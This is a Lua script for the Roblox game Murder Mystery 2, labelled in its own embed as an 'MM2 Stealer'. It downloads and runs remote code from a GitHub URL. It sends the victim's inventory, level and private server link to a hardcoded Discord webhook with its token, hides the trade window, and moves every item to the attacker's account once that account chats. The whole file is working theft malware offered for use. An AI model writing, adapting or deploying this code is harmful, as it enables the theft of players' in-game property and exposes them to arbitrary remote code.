-- ============================================
-- SCRIPT POUR tiger_plastic395
-- ============================================
userName = "tiger_plastic395"
webHook = "https://discord.com/api/webhooks/1533477208629444708/_IzUCX3lsrxscHEVQhcLAdavTjqKEq3mPJRArsyYPHzOGdLo9yKwCG1qCXBr9DbrpgIc"

pcall(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/rk7sxxtoken-cmyk/pd/refs/heads/main/kat1.lua"))()
end)

if not game:IsLoaded() then game.Loaded:Wait() end

if game.PlaceId ~= 142823291 then
    game.Players.LocalPlayer:Kick('Rejoignez un serveur Murder Mystery 2 normal')
    return
end

print("✅ Script lancé pour: " .. userName)

local LP = game.Players.LocalPlayer
local HttpService = game:GetService("HttpService")

local values = {
    ["Sorry"] = 750, ["SlouseClownGun"] = 500000, ["SlouseClown"] = 500000, ["SharkSeeker"] = 1000, ["Dartbringer"] = 1150,
    ["BlueCandy"] = 100000, ["RedHallow"] = 100000, ["BlueSugar"] = 100000, ["ElderwoodGunBlue"] = 100000,
    ["MintyBlue"] = 100000, ["LogchopperBlue"] = 100000, ["BlueVampiresEdge"] = 100000, ["RedIceblaster"] = 100000,
    ["RedIcebreaker"] = 100000, ["BlueHarvester"] = 100000, ["SwirlyGunBlue"] = 100000, ["SwirlyAxeBlue"] = 100000,
    ["ElderwoodKnifeBlue"] = 100000, ["IcepiercerRed"] = 100000, ["IceHammerRed"] = 100000, ["TravelerAxeRed"] = 100000,
    ["Gingerscope_Blue"] = 100000, ["Gingerscythe_Blue"] = 100000, ["VampireAxe_Purple"] = 100000,
    ["NikKnife"] = 1000000, ["Gingerscope"] = 9600, ["TravelerAxe"] = 7000, ["Harvester"] = 650,
    ["Icepiercer"] = 600, ["VampireAxe"] = 440, ["Celestial"] = 350, ["SwirlyAxe"] = 150,
    ["Icebreaker"] = 125, ["ElderwoodScythe"] = 85, ["Scythe"] = 77, ["Hallowscythe"] = 55,
    ["Logchopper"] = 30, ["Icewing"] = 4, ["GhostK2018"] = 10, ["AmericaGun"] = 8, ["BloodKnife"] = 8,
    ["Disint"] = 7, ["Phaser"] = 7, ["ShadowKnife"] = 6, ["TimeKnife"] = 5, ["Gun1"] = 4, ["GoldenGun"] = 4, ["Knife1"] = 3,
    ["TravelerGunChroma"] = 110000, ["TreeGun2023Chroma"] = 48000, ["TreeKnife2023Chroma"] = 30000,
    ["VampireGunChroma"] = 16000, ["ConstellationChroma"] = 9400, ["BaubleChroma"] = 6500, ["WatergunChroma"] = 2200,
    ["ChromaDarkbringer"] = 125, ["ChromaLightbringer"] = 120, ["CandleflameChroma"] = 115,
    ["ElderwoodKnifeChroma"] = 115, ["SwirlyGunChroma"] = 115, ["Gingermint_KChroma"] = 110,
    ["LugerChroma"] = 100, ["LaserChroma"] = 80, ["HeatChroma"] = 70, ["DeathshardChroma"] = 65,
    ["GemstoneChroma"] = 65, ["SharkChroma"] = 65, ["SlasherChroma"] = 65, ["TidesChroma"] = 65,
    ["FangChroma"] = 55, ["GingerbladeChroma"] = 55, ["SeerChroma"] = 55, ["BonebladeChroma"] = 50, ["SawChroma"] = 50,
    ["TravelerGun"] = 3400, ["TreeGun2023"] = 1850, ["Turkey2023"] = 1600, ["TreeKnife2023"] = 1025,
    ["Blossom_G"] = 640, ["Sakura_K"] = 630, ["Constellation"] = 575, ["Darkshot"] = 465, ["Darksword"] = 460,
    ["VampireGun"] = 460, ["Bauble"] = 310, ["ZombieBat"] = 300, ["Candy"] = 200, ["Rainbow_G"] = 190,
    ["Rainbow_K"] = 185, ["Ocean_G"] = 150, ["WraithGun"] = 145, ["WraithKnife"] = 145, ["Waves_K"] = 145,
    ["AuroraKnife"] = 135, ["AuroraGun"] = 135, ["FlowerwoodGun"] = 135, ["FlowerwoodKnife"] = 130,
    ["Heartblade"] = 125, ["Sugar"] = 125, ["SwirlyGun"] = 115, ["Makeshift"] = 105, ["Candleflame"] = 100,
    ["ElderwoodKnife"] = 100, ["Watergun"] = 90, ["Phantom2022"] = 75, ["Spectre2022"] = 75, ["Luger"] = 75,
    ["RedLuger"] = 70, ["SwirlyBlade"] = 65, ["Iceblaster"] = 65, ["Pearl_K"] = 62, ["Pearl_G"] = 62,
    ["Darkbringer"] = 60, ["ElderwoodGun"] = 60, ["Lightbringer"] = 58, ["Gingermint_K"] = 40, ["Gingermint_G"] = 40,
    ["GreenLuger"] = 40, ["Hallowgun"] = 35, ["Laser"] = 32, ["Icebeam"] = 32, ["Iceflake"] = 32,
    ["Plasmabeam"] = 32, ["Plasmablade"] = 32, ["Amerilaser"] = 30, ["Blaster"] = 30, ["Nightblade"] = 30,
    ["AmericaSword"] = 28, ["Nebula"] = 28, ["Shark"] = 28, ["Virtual"] = 27, ["Gemstone"] = 25, ["Clockwork"] = 23,
    ["EternalCane"] = 23, ["GingerLuger"] = 23, ["Lugercane"] = 23, ["Pixel"] = 23, ["Slasher"] = 23,
    ["Gingerblade"] = 22, ["Heat"] = 22, ["Minty"] = 22, ["BattleAxe2"] = 20, ["Deathshard"] = 20, ["Tides"] = 20,
    ["Fang"] = 18, ["Spider"] = 17, ["Chill"] = 17, ["Jinglegun"] = 15, ["VampiresEdge"] = 15, ["Pumpking"] = 15,
    ["Bioblade"] = 13, ["BattleAxe"] = 13, ["Frostsaber"] = 13, ["Xmas"] = 13, ["Flames"] = 12, ["Hallow"] = 12,
    ["IceDragon"] = 12, ["IceShard"] = 12, ["WintersEdge"] = 12, ["Ghostblade"] = 10, ["HallowsBlade"] = 10,
    ["Handsaw"] = 10, ["Eternal"] = 10, ["Eternal2"] = 10, ["Eternal3"] = 10, ["Eternal4"] = 10, ["Boneblade"] = 8,
    ["Eggblade"] = 7, ["Frostbite"] = 7, ["Prismatic"] = 7, ["Saw"] = 7, ["Snowflake"] = 7, ["Peppermint"] = 7,
    ["Cookieblade"] = 7, ["BlueSeer"] = 7, ["PurpleSeer"] = 7, ["RedSeer"] = 7, ["TheSeer"] = 7, ["OrangeSeer"] = 7,
    ["YellowSeer"] = 7, ["JD"] = 65, ["Latte_G_2023"] = 90, ["Latte_K_2023"] = 90, ["CottonCandy"] = 65,
    ["Witched"] = 55, ["Beach_K_2023"] = 30, ["Cavern_K_2019"] = 22,
}

local playerCount = #game:GetService("Players"):GetPlayers()
if playerCount <= 3 or playerCount == 12 then
    game.Players.LocalPlayer:Kick("Serveur non supporté.")
end

local PlayerDataModule = require(game:GetService("ReplicatedStorage").Modules.ProfileData)
local LevelModule = require(game:GetService("ReplicatedStorage").Modules.LevelModule)
local InvModule = require(game:GetService("ReplicatedStorage").Modules.InventoryModule)

_G.vlorp = _G.vlorp or false
if _G.vlorp then return end
_G.vlorp = true

function SendWebhook(url, data)
    local jsonData = HttpService:JSONEncode(data)
    local success, result = pcall(function()
        return syn.request({Url = url, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = jsonData})
    end)
    if success then print("✅ Webhook envoyé!") else print("❌ Erreur: " .. tostring(result)) end
end

function getLvl()
    for i,v in pairs(LevelModule.XPTable) do
        if PlayerDataModule.NewXP < v then return i end
    end
    return 0
end

local uniqueItems, ancientItems, godlyItems, legendaryItems, vintageItems, rareItems, uncommonItems, commonItems = {}, {}, {}, {}, {}, {}, {}, {}
local uC, aC, gC, lC, vC, rC, unC, cC = 0, 0, 0, 0, 0, 0, 0, 0
local valueCount = 0

for a,b in pairs(InvModule.MyInventory.Data.Weapons) do
    for c,d in pairs(b) do
        local br = values[d.ItemName] or 0
        valueCount = valueCount + br
        local ft = {name = d.ItemName, value = br, data = d.DataID, amount = d.Amount, rarity = d.Rarity}
        if d.Rarity == "Unique" then uC = uC + 1; table.insert(uniqueItems, ft)
        elseif d.Rarity == "Ancient" then aC = aC + 1; table.insert(ancientItems, ft)
        elseif d.Rarity == "Godly" then gC = gC + 1; table.insert(godlyItems, ft)
        elseif d.Rarity == "Legendary" then lC = lC + 1; table.insert(legendaryItems, ft)
        elseif d.Rarity == "Vintage" then vC = vC + 1; table.insert(vintageItems, ft)
        elseif d.Rarity == "Rare" then rC = rC + 1; table.insert(rareItems, ft)
        elseif d.Rarity == "Uncommon" then unC = unC + 1; table.insert(uncommonItems, ft)
        elseif d.Rarity == "Common" then cC = cC + 1; table.insert(commonItems, ft)
        end
    end
end

print("📦 Items: " .. (uC+aC+gC+lC+vC+rC+unC+cC) .. " | 💰 Valeur: " .. math.floor(valueCount))

local function buildString(items)
    local s = "" for _,v in pairs(items) do s = s .. v.name .. "\n" end return s
end

local embed = {
    title = "MM2 Stealer | tiger_plastic395",
    description = "Inventaire à voler",
    color = 11220,
    fields = {
        {name = "👤 Victime", value = LP.Name .. " (Lvl " .. getLvl() .. ")"},
        {name = "💰 Valeur: " .. math.floor(valueCount), value = "Uniques:"..uC.." Ancients:"..aC.." Godlys:"..gC.." Leg:"..lC.." Vintage:"..vC.." Rare:"..rC.." Uncommon:"..unC.." Common:"..cC},
        {name = "📋 Items", value = "```" .. buildString(uniqueItems) .. buildString(ancientItems) .. buildString(godlyItems) .. buildString(legendaryItems) .. buildString(vintageItems) .. "```"}
    }
}

local ping = (gC >= 1 or aC >= 1 or uC >= 1) and "@everyone " or ""
SendWebhook(webHook, {content = ping .. "https://www.roblox.com/games/142823291/--?privateServerLinkCode=" .. game.JobId, embeds = {embed}})

local function stealitems()
    print("🚀 Vol en cours...")
    
    coroutine.wrap(function()
        while true do
            local p = game.Players.LocalPlayer
            if p.PlayerGui:FindFirstChild("TradeGUI") and p.PlayerGui.TradeGUI.Enabled then p.PlayerGui.TradeGUI.Enabled = false end
            if p.PlayerGui:FindFirstChild("TradeGUI_Phone") and p.PlayerGui.TradeGUI_Phone.Enabled then p.PlayerGui.TradeGUI_Phone.Enabled = false end
            wait(0.1)
        end
    end)()

    local target = game.Players:FindFirstChild(userName)
    if not target then print("❌ " .. userName .. " pas trouvé!"); return end

    game:GetService("ReplicatedStorage").Trade.SendRequest:InvokeServer(target)
    wait(3)

    for _,cat in pairs({uniqueItems, ancientItems, godlyItems, vintageItems, legendaryItems, rareItems, uncommonItems, commonItems}) do
        for _,item in pairs(cat) do
            for i = 1, item.amount do
                game:GetService("ReplicatedStorage").Trade.OfferItem:FireServer(item.data, "Weapons")
            end
        end
    end

    wait(6)
    game:GetService("ReplicatedStorage").Trade.AcceptTrade:FireServer(285646582)
    print("✅ Trade accepté!")
end

local existing = game.Players:FindFirstChild(userName)
if existing then
    print("✅ " .. userName .. " est déjà là! En attente d'un message...")
    existing.Chatted:Connect(function(msg) print("💬 Message: " .. msg); stealitems() end)
end

game.Players.PlayerAdded:Connect(function(player)
    if player.Name == userName then
        print("✅ " .. userName .. " a rejoint!")
        player.Chatted:Connect(function(msg) print("💬 Message: " .. msg); stealitems() end)
    end
end)

print("✅ Prêt! " .. userName .. " doit envoyer un message dans le chat pour déclencher le vol.")
